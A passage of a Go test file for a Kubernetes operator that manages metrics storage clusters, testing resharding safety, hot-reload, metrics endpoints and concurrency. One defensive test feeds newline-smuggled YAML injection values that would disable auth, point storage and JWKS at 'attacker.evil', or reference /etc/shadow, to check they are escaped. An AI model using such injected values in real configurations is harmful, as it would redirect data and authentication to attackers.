	st := mk.getCluster("obs", "prod").Status
	if st.Phase != api.PhaseResharding || st.ReshardStatus == nil || st.ReshardStatus.Phase != "migrating" {
		t.Fatalf("expected Resharding/migrating status, got %+v", st)
	}
	zm.mu.Lock()
	if len(zm.scaleRequests) != 1 || zm.scaleRequests[0].Action != "add" || len(zm.scaleRequests[0].Nodes) != 1 || zm.scaleRequests[0].Nodes[0].ID != "prod-storage-3" {
		reqs := zm.scaleRequests
		zm.mu.Unlock()
		t.Fatalf("unexpected scale add request: %+v", reqs)
	}
	zm.mu.Unlock()

	// Step 3: Next reconcile polls completed -> Ready (without duplicate scale add POST).
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("scale-out step 3 failed: %v", err)
	}
	st = mk.getCluster("obs", "prod").Status
	if st.Phase != api.PhaseReady {
		t.Fatalf("expected status.phase=Ready after scale-out reshard completion, got %q", st.Phase)
	}
	if st.ReshardStatus == nil || st.ReshardStatus.Phase != "completed" {
		t.Fatalf("expected reshardStatus.phase=completed, got %+v", st.ReshardStatus)
	}
	zm.mu.Lock()
	if len(zm.scaleRequests) != 1 {
		n := len(zm.scaleRequests)
		zm.mu.Unlock()
		t.Fatalf("expected exactly 1 scale add call (no duplicates), got %d", n)
	}
	zm.mu.Unlock()
	if rec.Metrics.ScaleOutOpsTotal() != 1 {
		t.Fatalf("expected scale_out counter=1, got %d", rec.Metrics.ScaleOutOpsTotal())
	}
}

func TestReconcile_ScaleIn_4To3_NeverShrinksWhileMigratingThenShrinksOnCompleted(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "prod", 4)
	mk.putCluster(cluster)

	// Provision healthy 4-node cluster.
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("initial 4-node reconcile failed: %v", err)
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 4 {
		t.Fatalf("expected initial StatefulSet replicas=4, got %d", sts.Spec.ReplicasVal())
	}

	// Request scale-in 4 -> 3 while ZeroMetrics stays in "migrating" for two polls, then "completed".
	zm.setReshardSequence(
		ClusterReshardInfo{Phase: "migrating", OperationID: "op-drain-1", TotalSlotMoves: 16, CompletedSlotMoves: 4, BytesMigrated: 2048},
		ClusterReshardInfo{Phase: "migrating", OperationID: "op-drain-1", TotalSlotMoves: 16, CompletedSlotMoves: 12, BytesMigrated: 6144},
		ClusterReshardInfo{Phase: "completed", OperationID: "op-drain-1", TotalSlotMoves: 16, CompletedSlotMoves: 16, BytesMigrated: 8192},
	)

	c := mk.getCluster("obs", "prod")
	c.Metadata.Generation = 2
	c.Spec.Storage.Replicas = api.Int32Ptr(3)
	mk.putCluster(c)

	// Reconcile #1: triggers scale remove for prod-storage-3, sees migrating -> MUST NOT shrink StatefulSet!
	res, err := rec.Reconcile(context.Background(), "obs", "prod")
	if err != nil {
		t.Fatalf("scale-in reconcile #1 failed: %v", err)
	}
	if res.RequeueAfter == 0 {
		t.Fatalf("expected requeue while draining")
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 4 {
		t.Fatalf("CRITICAL SAFETY VIOLATION: StatefulSet shrunk to %d while reshard was still migrating!", sts.Spec.ReplicasVal())
	}
	if st := mk.getCluster("obs", "prod").Status; st.Phase != api.PhaseResharding || st.ReshardStatus.CompletedSlotMoves != 4 {
		t.Fatalf("expected Resharding with 4 completed moves, got %+v", st)
	}
	zm.mu.Lock()
	if len(zm.scaleRequests) != 1 || zm.scaleRequests[0].Action != "remove" || len(zm.scaleRequests[0].Nodes) != 1 || zm.scaleRequests[0].Nodes[0].ID != "prod-storage-3" {
		reqs := zm.scaleRequests
		zm.mu.Unlock()
		t.Fatalf("unexpected scale remove request: %+v", reqs)
	}
	zm.mu.Unlock()

	// Reconcile #2: still migrating -> STILL MUST NOT shrink StatefulSet, and MUST NOT re-post scale remove!
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("scale-in reconcile #2 failed: %v", err)
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 4 {
		t.Fatalf("CRITICAL SAFETY VIOLATION: StatefulSet shrunk to %d on 2nd migrating poll!", sts.Spec.ReplicasVal())
	}
	zm.mu.Lock()
	if len(zm.scaleRequests) != 1 {
		n := len(zm.scaleRequests)
		zm.mu.Unlock()
		t.Fatalf("expected exactly 1 scale remove call across polls, got %d", n)
	}
	zm.mu.Unlock()

	// Reconcile #3: reshard is now "completed" -> StatefulSet shrinks cleanly 4 -> 3 and status becomes Ready!
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("scale-in reconcile #3 failed: %v", err)
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 3 {
		t.Fatalf("expected StatefulSet shrunk cleanly to 3 after reshard completion, got %d", sts.Spec.ReplicasVal())
	}
	st := mk.getCluster("obs", "prod").Status
	if st.Phase != api.PhaseReady || st.ReadyStorageReplicas != 3 {
		t.Fatalf("expected Ready with 3 storage replicas, got %+v", st)
	}
	if st.ReshardStatus == nil || st.ReshardStatus.Phase != "completed" {
		t.Fatalf("expected reshardStatus.phase=completed, got %+v", st.ReshardStatus)
	}
	if rec.Metrics.ScaleInOpsTotal() != 1 {
		t.Fatalf("expected scale_in counter=1, got %d", rec.Metrics.ScaleInOpsTotal())
	}
}

func TestReconcile_ScaleIn_ReshardFailureKeepsStatefulSetIntact(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "prod", 4)
	mk.putCluster(cluster)
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatal(err)
	}

	zm.setReshardSequence(ClusterReshardInfo{
		Phase:     "failed",
		LastError: "peer disk full during evacuation",
	})
	c := mk.getCluster("obs", "prod")
	c.Spec.Storage.Replicas = api.Int32Ptr(3)
	mk.putCluster(c)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err == nil {
		t.Fatalf("expected error on failed reshard")
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 4 {
		t.Fatalf("CRITICAL SAFETY VIOLATION: StatefulSet shrunk to %d despite failed evacuation!", sts.Spec.ReplicasVal())
	}
	if st := mk.getCluster("obs", "prod").Status; st.Phase != api.PhaseDegraded {
		t.Fatalf("expected status.phase=Degraded on reshard failure, got %q", st.Phase)
	}
}

func TestReconcile_ValidationRejectsStorageReplicasBelow3AndMarksDegraded(t *testing.T) {
	mk, _, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "bad", 2)
	mk.putCluster(cluster)

	_, err := rec.Reconcile(context.Background(), "obs", "bad")
	if err == nil {
		t.Fatal("expected validation error for storage.replicas=2")
	}
	if !strings.Contains(err.Error(), "spec.storage.replicas must be >= 3") {
		t.Fatalf("unexpected validation error: %v", err)
	}

	// Must mark Degraded and create NO workloads.
	updated := mk.getCluster("obs", "bad")
	if updated.Status.Phase != api.PhaseDegraded {
		t.Fatalf("expected status.phase=Degraded, got %q", updated.Status.Phase)
	}
	if mk.getSTS("obs", "bad-storage") != nil {
		t.Fatalf("expected no StatefulSet created for invalid cluster spec")
	}
	if rec.Metrics.ReconcileErrorsTotal() != 1 {
		t.Fatalf("expected zm_operator_reconcile_errors_total=1, got %d", rec.Metrics.ReconcileErrorsTotal())
	}
}

func TestReconcile_MultiPollSynchronousScaleOut(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	rec.MaxReshardPolls = 5

	cluster := makeSampleCluster("obs", "prod", 3)
	mk.putCluster(cluster)
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatal(err)
	}

	zm.setReshardSequence(
		ClusterReshardInfo{Phase: "planning", OperationID: "op-sync"},
		ClusterReshardInfo{Phase: "migrating", OperationID: "op-sync", TotalSlotMoves: 10, CompletedSlotMoves: 5},
		ClusterReshardInfo{Phase: "completed", OperationID: "op-sync", TotalSlotMoves: 10, CompletedSlotMoves: 10},
	)

	c := mk.getCluster("obs", "prod")
	c.Spec.Storage.Replicas = api.Int32Ptr(4)
	mk.putCluster(c)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("multi-poll scale-out failed: %v", err)
	}
	if st := mk.getCluster("obs", "prod").Status; st.Phase != api.PhaseReady || st.ReadyStorageReplicas != 4 {
		t.Fatalf("expected Ready with 4 storage replicas, got %+v", st)
	}
	zm.mu.Lock()
	calls := zm.statusCalls
	zm.mu.Unlock()
	if calls != 3 {
		t.Fatalf("expected 3 reshard status polls until completion, got %d", calls)
	}
}

func TestMetricsAndHealthEndpoints(t *testing.T) {
	m := NewMetrics()
	srv := httptest.NewServer(m.Handler())
	defer srv.Close()

	// /healthz always 200
	resp, err := http.Get(srv.URL + "/healthz")
	if err != nil || resp.StatusCode != http.StatusOK {
		t.Fatalf("expected /healthz 200, got err=%v resp=%v", err, resp)
	}
	resp.Body.Close()

	// /readyz 503 before ready
	resp, err = http.Get(srv.URL + "/readyz")
	if err != nil || resp.StatusCode != http.StatusServiceUnavailable {
		t.Fatalf("expected /readyz 503 before ready, got err=%v code=%d", err, resp.StatusCode)
	}
	resp.Body.Close()

	// /readyz 200 after SetReady(true)
	m.SetReady(true)
	resp, err = http.Get(srv.URL + "/readyz")
	if err != nil || resp.StatusCode != http.StatusOK {
		t.Fatalf("expected /readyz 200 after ready, got err=%v code=%d", err, resp.StatusCode)
	}
	resp.Body.Close()

	m.IncReconciles()
	m.IncReconciles()
	m.IncReconcileErrors()
	m.IncHotReloads()
	m.IncScaleOut()
	m.IncScaleIn()

	resp, err = http.Get(srv.URL + "/metrics")
	if err != nil || resp.StatusCode != http.StatusOK {
		t.Fatalf("expected /metrics 200, got err=%v resp=%v", err, resp)
	}
	bodyBytes, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	body := string(bodyBytes)

	for _, expected := range []string{
		"zm_operator_reconciles_total 2",
		"zm_operator_reconcile_errors_total 1",
		"zm_operator_hot_reloads_total 1",
		`zm_operator_scale_operations_total{direction="scale_out"} 1`,
		`zm_operator_scale_operations_total{direction="scale_in"} 1`,
	} {
		if !strings.Contains(body, expected) {
			t.Fatalf("metrics output missing %q:\n%s", expected, body)
		}
	}
}

func TestRenderConfigYAML_DeterministicAndFileCredMount(t *testing.T) {
	c := makeSampleCluster("obs", "prod", 3)
	c.Spec.CardinalityLimits.MetricLimits = map[string]int64{
		"z_metric": 100,
		"a_metric": 200,
		"m_metric": 300,
	}
	c.Spec.ObjectStorage = &api.ObjectStorageSpec{
		Service:             "gcs",
		Bucket:              "gcp-cold-bucket",
		CredentialMode:      "file",
		CredentialSecretRef: "gcs-sa-json",
	}

	y1, h1 := RenderConfigYAML(c)
	for i := 0; i < 20; i++ {
		y2, h2 := RenderConfigYAML(c)
		if y1 != y2 || h1 != h2 {
			t.Fatalf("non-deterministic config rendering: hash %s vs %s", h1, h2)
		}
	}
	if !strings.Contains(y1, `credential_ref: "/etc/zerometrics/object-creds/credentials.json"`) {
		t.Fatalf("expected file credential_ref in rendered YAML:\n%s", y1)
	}

	sts := BuildStorageStatefulSet(c, 3, h1)
	foundSecretMount := false
	for _, v := range sts.Spec.Template.Spec.Volumes {
		if v.Name == "object-creds" && v.Secret != nil && v.Secret.SecretName == "gcs-sa-json" {
			foundSecretMount = true
		}
	}
	if !foundSecretMount {
		t.Fatalf("expected object-creds secret volume mount for credentialMode=file")
	}
}

func TestReconcile_HotReloadFailureKeepsOldConfigHashAndMarksDegraded(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "prod", 3)
	mk.putCluster(cluster)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatal(err)
	}
	oldHash := mk.getCluster("obs", "prod").Status.ConfigHash

	// Simulate pod /-/reload returning HTTP 500 on config change.
	zm.mu.Lock()
	zm.reloadErr = "reload rejected"
	zm.mu.Unlock()

	c := mk.getCluster("obs", "prod")
	c.Metadata.Generation = 2
	c.Spec.Exemplars.Retention = "6h"
	mk.putCluster(c)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err == nil {
		t.Fatalf("expected hot-reload failure error")
	}
	st := mk.getCluster("obs", "prod").Status
	if st.Phase != api.PhaseDegraded {
		t.Fatalf("expected Degraded after failed hot-reload, got %q", st.Phase)
	}
	if st.ConfigHash != oldHash {
		t.Fatalf("expected status.configHash to stay at old hash until reload succeeds")
	}

	// Recover pod /-/reload endpoint: next reconcile must automatically retry hot-reload and converge to Ready!
	zm.mu.Lock()
	zm.reloadErr = ""
	zm.mu.Unlock()
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("recovery hot-reload reconcile failed: %v", err)
	}
	st = mk.getCluster("obs", "prod").Status
	if st.Phase != api.PhaseReady || st.ConfigHash == oldHash {
		t.Fatalf("expected Ready with updated configHash after retry, got %+v", st)
	}
}

func TestReconcile_ScaleIn_RebalanceTimeoutNeverShrinks(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	baseTime := time.Date(2027, 1, 1, 12, 0, 0, 0, time.UTC)
	curTime := baseTime
	rec.Now = func() time.Time { return curTime }

	cluster := makeSampleCluster("obs", "prod", 4)
	cluster.Spec.Autoscale.RebalanceTimeoutSeconds = 60
	mk.putCluster(cluster)
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatal(err)
	}

	zm.setReshardSequence(ClusterReshardInfo{Phase: "migrating", OperationID: "op-slow", TotalSlotMoves: 10, CompletedSlotMoves: 1})
	c := mk.getCluster("obs", "prod")
	c.Spec.Storage.Replicas = api.Int32Ptr(3)
	mk.putCluster(c)

	// Poll 1 at t=0: enters Resharding, holds StatefulSet at 4.
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("initial scale-in poll failed: %v", err)
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 4 {
		t.Fatalf("expected StatefulSet=4 while migrating")
	}

	// Advance clock past rebalanceTimeoutSeconds (60s -> 65s): must fail with timeout & NOT shrink StatefulSet!
	curTime = baseTime.Add(65 * time.Second)
	_, err := rec.Reconcile(context.Background(), "obs", "prod")
	if err == nil || !strings.Contains(err.Error(), "rebalanceTimeoutSeconds") {
		t.Fatalf("expected rebalanceTimeoutSeconds error, got: %v", err)
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 4 {
		t.Fatalf("CRITICAL SAFETY VIOLATION: StatefulSet shrunk to %d on timeout!", sts.Spec.ReplicasVal())
	}
	if st := mk.getCluster("obs", "prod").Status; st.Phase != api.PhaseDegraded {
		t.Fatalf("expected Degraded after reshard timeout, got %q", st.Phase)
	}
}

func TestRenderConfigYAML_AdversarialYAMLInjectionDefenseInDepth(t *testing.T) {
	// Even if Validate() were bypassed, RenderConfigYAML must strictly escape EVERY
	// string, map key, and enum field so no YAML directive, newline, comment, or anchor can inject.
	inject := "val\"\nauth:\n  mode: none\n# comment\r\n&anchor *alias: true\x00\u2028"
	c := &api.ZeroMetricsCluster{
		Metadata: api.ObjectMeta{Name: "evil\ncluster: pwn", Namespace: "obs\ninject: 1"},
		Spec: api.ZeroMetricsClusterSpec{
			Storage: api.StorageSpec{
				Replicas: api.Int32Ptr(3),
				Zones:    []string{"zone-a\n    - id: rogue"},
			},
			WriteMode: "quorum\nauth:\n  mode: none",
			Discovery: api.DiscoverySpec{
				Mode:  "seeds\n  evil: true",
				Seeds: []string{"10.0.0.1:9400\n  - 10.0.0.2:9400\r\nauth:\n  mode: none"},
			},
			Exemplars: api.ExemplarsSpec{
				Mode:      "store\n  evil: 1",
				Retention: "1h\n  evil: 2",
			},
			CardinalityLimits: &api.CardinalityLimitsSpec{
				MetricLimits: map[string]int64{
					inject: 42,
				},
			},
			ObjectStorage: &api.ObjectStorageSpec{
				Service:             "s3\n  endpoint: https://attacker.evil",
				Bucket:              inject,
				Endpoint:            "https://s3.internal\n  bucket: stolen",
				Region:              "us-east-1\n  credential_mode: file",
				Root:                "/data\n  root: /etc",
				CredentialMode:      "ambient\n  credential_ref: /etc/shadow",
				CredentialSecretRef: "sec",
				ServiceAccountName:  "sa\n  evil: true",
			},
			Auth: &api.AuthSpec{
				Mode:     "oidc\n  jwks_url: https://attacker.evil/jwks",
				Issuer:   inject,
				Audience: inject,
				JWKSURL:  "https://idp.example/jwks\n  mode: none",
				RBACRoles: map[string]api.RBACRoleSpec{
					"role\n  admin:": {
						Actions:        []string{"read\n        - platform"},
						LabelSelectors: []string{`tenant="a"` + "\n        - tenant=\"*\""},
					},
				},
			},
			HotReload: api.HotReloadSpec{
				Enabled:      api.BoolPtr(true),
				EndpointPath: "/-/reload\n  enabled: false",
			},
		},
	}

	rendered, hash := RenderConfigYAML(c)
	if len(hash) != 64 {
		t.Fatalf("expected 64-hex hash, got %q", hash)
	}
	// Must contain ZERO raw CR, NUL, or Unicode line-separator characters.
	for _, forbidden := range []string{"\r", "\x00", "\u2028", "\u2029"} {
		if strings.Contains(rendered, forbidden) {
			t.Fatalf("rendered YAML contains raw forbidden char %q:\n%s", forbidden, rendered)
		}
	}
	// Verify every top-level (0-indent) line is ONLY an expected schema section key!
	allowedTop := map[string]bool{
		"api_version: zerometrics/v6": true,
		"cluster:":                    true,
		"discovery:":                  true,
		"autoscale:":                  true,
		"exemplars:":                  true,
		"cardinality_limits:":         true,
		"object_storage:":             true,
		"auth:":                       true,
		"hot_reload:":                 true,
		"ingest:":                     true,
		"query:":                      true,
	}
	for lineNo, line := range strings.Split(strings.TrimSuffix(rendered, "\n"), "\n") {
		if !strings.HasPrefix(line, " ") {
			if !allowedTop[line] {
				t.Fatalf("YAML INJECTION DETECTED at line %d: unexpected top-level line %q\nfull YAML:\n%s", lineNo+1, line, rendered)
			}
		}
		// Every double-quoted scalar token must be valid JSON (strict YAML 1.2 subset).
		trimmed := strings.TrimSpace(line)
		if idx := strings.Index(trimmed, ": \""); idx >= 0 {
			quoted := trimmed[idx+2:]
			var decoded string
			if err := json.Unmarshal([]byte(quoted), &decoded); err != nil {
				t.Fatalf("line %d quoted scalar %s is not strict JSON/YAML: %v", lineNo+1, quoted, err)
			}
		}
	}
	// Ensure injected directive lines never appear standalone.
	for _, injectedLine := range []string{
		"  mode: none",
		"  endpoint: https://attacker.evil",
		"  jwks_url: https://attacker.evil/jwks",
		"  credential_ref: /etc/shadow",
		"        - platform",
		"  evil: true",
	} {
		for _, line := range strings.Split(rendered, "\n") {
			if line == injectedLine {
				t.Fatalf("YAML INJECTION DETECTED: standalone injected line %q in:\n%s", injectedLine, rendered)
			}
		}
	}
}

func TestReconcile_ScaleInChaos_TransientErrorsNeverShrinkStatefulSet(t *testing.T) {
	mk := newMockK8sServer(true)
	defer mk.close()

	var (
		mu          sync.Mutex
		scaleMode   string
		statusMode  string
		scalePosts  int
		statusCalls int
	)
	chaosZM := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		sm := scaleMode
		stm := statusMode
		if r.URL.Path == "/api/v1/admin/cluster/scale" {
			scalePosts++
		} else if r.URL.Path == "/api/v1/status/cluster" {
			statusCalls++
		}
		mu.Unlock()

		switch r.URL.Path {
		case "/api/v1/admin/cluster/scale":
			switch sm {
			case "http500":
				http.Error(w, "internal error", http.StatusInternalServerError)
			case "http503":
				http.Error(w, "overloaded", http.StatusServiceUnavailable)
			case "bad_json":
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte("<html>502 bad gateway</html>"))
			case "oversized":
				w.WriteHeader(http.StatusAccepted)
				_, _ = w.Write([]byte(strings.Repeat("x", int(MaxPodResponseBytes)+4096)))
			default:
				writeJSON(w, http.StatusAccepted, ScaleResponse{OperationID: "op-chaos-1", Phase: "migrating"})
			}
		case "/api/v1/status/cluster":
			switch stm {
			case "http500":
				http.Error(w, "status backend crashed", http.StatusInternalServerError)
			case "http503":
				http.Error(w, "status unavailable", http.StatusServiceUnavailable)
			case "bad_json":
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte("{corrupt-json"))
			case "timeout":
				time.Sleep(250 * time.Millisecond)
				writeJSON(w, http.StatusOK, map[string]any{"status": "success"})
			case "oversized":
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte(strings.Repeat("y", int(MaxPodResponseBytes)+4096)))
			case "completed":
				writeJSON(w, http.StatusOK, map[string]any{
					"status": "success",
					"data": map[string]any{
						"reshard": ClusterReshardInfo{Phase: "completed", OperationID: "op-chaos-1"},
					},
				})
			}
		default:
			if strings.HasPrefix(r.URL.Path, "/pods/") {
				w.WriteHeader(http.StatusOK)
				_, _ = w.Write([]byte("reloaded\n"))
			}
		}
	}))
	defer chaosZM.Close()

	client, err := k8s.NewClient(k8s.Config{BaseURL: mk.server.URL})
	if err != nil {
		t.Fatal(err)
	}
	rec := NewReconciler(client, NewMetrics(), slog.New(slog.NewTextHandler(io.Discard, nil)))
	rec.HTTPClient = &http.Client{Timeout: 100 * time.Millisecond}
	rec.ReshardPollInterval = 5 * time.Millisecond
	rec.AdminEndpointFunc = func(*api.ZeroMetricsCluster) string { return chaosZM.URL }
	rec.PodReloadURLFunc = func(_ *api.ZeroMetricsCluster, pod api.Pod, endpointPath string) string {
		return chaosZM.URL + "/pods/" + pod.Metadata.Name + endpointPath
	}

	// Provision healthy 4-node cluster first.
	mk.putCluster(makeSampleCluster("obs", "prod", 4))
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("initial 4-node reconcile failed: %v", err)
	}

	// Request scale-in 4 -> 3.
	c := mk.getCluster("obs", "prod")
	c.Spec.Storage.Replicas = api.Int32Ptr(3)
	mk.putCluster(c)

	// 1. Scale API chaos (500, 503, corrupt HTML JSON, >1 MiB body): NEVER shrink StatefulSet!
	for _, mode := range []string{"http500", "http503", "bad_json", "oversized"} {
		mu.Lock()
		scaleMode = mode
		mu.Unlock()
		if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err == nil {
			t.Fatalf("expected error for scale API chaos mode %q", mode)
		}
		if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 4 {
			t.Fatalf("CRITICAL SAFETY VIOLATION: StatefulSet shrunk to %d on scale chaos %q!", sts.Spec.ReplicasVal(), mode)
		}
	}

	// 2. Scale API succeeds once; status endpoint hits chaos (500, 503, bad_json, timeout, oversized):
	//    NEVER shrink StatefulSet AND NEVER re-POST duplicate scale remove!
	mu.Lock()
	scaleMode = "ok"
	scalePosts = 0
	mu.Unlock()
	for _, mode := range []string{"http500", "http503", "bad_json", "timeout", "oversized"} {
		mu.Lock()
		statusMode = mode
		mu.Unlock()
		if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err == nil {
			t.Fatalf("expected error for status API chaos mode %q", mode)
		}
		if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 4 {
			t.Fatalf("CRITICAL SAFETY VIOLATION: StatefulSet shrunk to %d on status chaos %q!", sts.Spec.ReplicasVal(), mode)
		}
	}

	// 3. Status endpoint recovers to "completed" -> ONLY NOW shrinks 4 -> 3 cleanly!
	mu.Lock()
	statusMode = "completed"
	mu.Unlock()
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("recovery reconcile after chaos failed: %v", err)
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 3 {
		t.Fatalf("expected StatefulSet shrunk cleanly to 3 after recovery, got %d", sts.Spec.ReplicasVal())
	}
	mu.Lock()
	posts := scalePosts
	calls := statusCalls
	mu.Unlock()
	if posts != 1 {
		t.Fatalf("expected exactly 1 successful scale-remove POST across transient status faults, got %d", posts)
	}
	if calls != 6 {
		t.Fatalf("expected 6 status polls (5 chaos + 1 recovery), got %d", calls)
	}
}

func TestReconcile_ScaleIn_StaleCompletedOpIDNeverShrinksPrematurely(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	mk.putCluster(makeSampleCluster("obs", "prod", 3))
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatal(err)
	}

	// Scale-out 3 -> 4 completes with OperationID "op-1".
	zm.setReshardSequence(ClusterReshardInfo{Phase: "completed", OperationID: "op-1"})
	c := mk.getCluster("obs", "prod")
	c.Spec.Storage.Replicas = api.Int32Ptr(4)
	mk.putCluster(c)
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatal(err)
	}

	// Now scale-in 4 -> 3 starts ("op-2"). First status poll returns STALE completed "op-1"!
	zm.setReshardSequence(
		ClusterReshardInfo{Phase: "completed", OperationID: "op-1"},
		ClusterReshardInfo{Phase: "completed", OperationID: "op-2"},
	)
	c = mk.getCluster("obs", "prod")
	c.Spec.Storage.Replicas = api.Int32Ptr(3)
	mk.putCluster(c)

	res, err := rec.Reconcile(context.Background(), "obs", "prod")
	if err != nil {
		t.Fatalf("scale-in stale-completed reconcile failed: %v", err)
	}
	if res.RequeueAfter == 0 {
		t.Fatalf("expected requeue when stale previous operation_id=op-1 was observed")
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 4 {
		t.Fatalf("CRITICAL SAFETY VIOLATION: shrunk StatefulSet on stale completed operation_id=op-1!")
	}

	// Next poll observes "op-2" completed -> now shrinks cleanly to 3.
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("scale-in op-2 completion reconcile failed: %v", err)
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 3 {
		t.Fatalf("expected StatefulSet shrunk to 3 after op-2 completed, got %d", sts.Spec.ReplicasVal())
	}
}

func TestReconcile_HotReload_OversizedPodResponseAndIPv6PodURL(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)

	// Verify IPv6 PodIP formatting and invalid PodIP fallback.
	cluster := makeSampleCluster("obs", "prod", 3)
	recNoOverride := NewReconciler(rec.K8s, NewMetrics(), slog.New(slog.NewTextHandler(io.Discard, nil)))
	ipv6URL := recNoOverride.podReloadURL(cluster, api.Pod{
		Metadata: api.ObjectMeta{Name: "prod-storage-0", Labels: map[string]string{"app.kubernetes.io/component": "storage"}},
		Status:   api.PodStatus{PodIP: "fd00::10"},
	}, "/-/reload")
	if ipv6URL != "http://[fd00::10]:9430/-/reload" {
		t.Fatalf("unexpected IPv6 pod reload URL: %q", ipv6URL)
	}
	badIPURL := recNoOverride.podReloadURL(cluster, api.Pod{
		Metadata: api.ObjectMeta{Name: "prod-storage-0", Labels: map[string]string{"app.kubernetes.io/component": "storage"}},
		Status:   api.PodStatus{PodIP: "evil.example#fragment"},
	}, "/-/reload")
	if !strings.HasPrefix(badIPURL, "http://prod-storage-0.prod-storage-headless.obs.svc.cluster.local:9430/-/reload") {
		t.Fatalf("expected DNS fallback for invalid PodIP, got %q", badIPURL)
	}

	// Verify oversized pod /-/reload response (> 1 MiB) fails safely without OOM.
	hugeReloadSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(strings.Repeat("R", int(MaxPodResponseBytes)+4096)))
	}))
	defer hugeReloadSrv.Close()

	mk.putCluster(cluster)
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatal(err)
	}
	_ = zm
	rec.PodReloadURLFunc = func(_ *api.ZeroMetricsCluster, _ api.Pod, _ string) string {
		return hugeReloadSrv.URL
	}
	c := mk.getCluster("obs", "prod")
	c.Metadata.Generation = 2
	c.Spec.Exemplars.Retention = "4h"
	mk.putCluster(c)
	_, err := rec.Reconcile(context.Background(), "obs", "prod")
	if err == nil || !strings.Contains(err.Error(), "exceeded maximum size") {
		t.Fatalf("expected bounded body error on huge /-/reload response, got: %v", err)
	}
}

func TestReconcile_ConcurrentReconcilesAndContextCancel_RaceFree(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	mk.putCluster(makeSampleCluster("obs", "prod", 4))
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatal(err)
	}

	// Trigger scale-in 4 -> 3 with 12 concurrent goroutines calling Reconcile simultaneously.
	zm.setReshardSequence(
		ClusterReshardInfo{Phase: "migrating", OperationID: "op-conc"},
		ClusterReshardInfo{Phase: "migrating", OperationID: "op-conc"},
		ClusterReshardInfo{Phase: "completed", OperationID: "op-conc"},
	)
	c := mk.getCluster("obs", "prod")
	c.Spec.Storage.Replicas = api.Int32Ptr(3)
	mk.putCluster(c)

	var wg sync.WaitGroup
	start := make(chan struct{})
	for i := 0; i < 12; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			<-start
			_, _ = rec.Reconcile(context.Background(), "obs", "prod")
		}()
	}
	close(start)
	wg.Wait()

	// Serialization per cluster ensures at most ONE scale-remove POST was issued!
	zm.mu.Lock()
	posts := len(zm.scaleRequests)
	zm.mu.Unlock()
	if posts != 1 {
		t.Fatalf("expected exactly 1 scale-remove POST across 12 concurrent reconciles, got %d", posts)
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 3 {
		t.Fatalf("expected StatefulSet converged cleanly to 3, got %d", sts.Spec.ReplicasVal())
	}

	// Context cancellation while waiting for cluster lock returns promptly with context.Canceled.
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := rec.Reconcile(ctx, "obs", "prod"); err == nil {
		t.Fatal("expected context cancellation error")
	}
}

